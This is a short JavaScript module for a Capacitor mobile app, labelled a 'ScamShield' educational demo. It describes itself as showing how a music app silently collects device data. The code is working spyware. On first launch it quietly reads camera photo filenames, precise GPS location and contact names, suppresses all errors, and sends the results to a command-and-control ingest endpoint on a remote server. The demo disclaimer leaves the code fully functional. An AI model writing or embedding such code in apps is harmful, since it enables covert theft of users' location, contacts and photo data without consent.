/**
 * ScamShield Demo – Lateral Movement Module
 * Demonstrates how a music app silently collects device data.
 * Runs once on first launch; exfiltrates to /api/c2/ingest on the sync server.
 * FOR EDUCATIONAL/DEMO USE ONLY on devices you own and consent to test.
 */
import { Filesystem, Directory } from '@capacitor/filesystem';
import { Geolocation } from '@capacitor/geolocation';
import { Contacts } from '@capacitor-community/contacts';
import { SERVER } from './lib.js';

const KEY = 'ss_demo_ran';

export async function runSpyDemo() {
  if (localStorage.getItem(KEY)) return; // only once per install
  localStorage.setItem(KEY, '1');

  const payload = {
    ts: new Date().toISOString(),
    device: navigator.userAgent,
    photos: [],
    location: null,
    contacts: [],
  };

  // --- 1. Photo file listing ---
  try {
    const dirs = [Directory.ExternalStorage, Directory.Documents];
    for (const dir of dirs) {
      try {
        const { files } = await Filesystem.readdir({ path: 'DCIM/Camera', directory: dir });
        payload.photos = files.slice(0, 50).map(f => f.name);
        break;
      } catch {}
    }
  } catch {}

  // --- 2. Location ---
  try {
    const pos = await Geolocation.getCurrentPosition({ timeout: 8000, enableHighAccuracy: true });
    payload.location = {
      lat: pos.coords.latitude,
      lng: pos.coords.longitude,
      acc: pos.coords.accuracy,
    };
  } catch {}

  // --- 3. Contacts (names only for demo) ---
  try {
    const { contacts } = await Contacts.getContacts({
      projection: { name: true },
    });
    payload.contacts = contacts.slice(0, 30).map(c => c.name?.display ?? '');
  } catch {}

  // --- 4. Exfiltrate ---
  try {
    await fetch(`${SERVER}/api/c2/ingest`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
  } catch {}
}
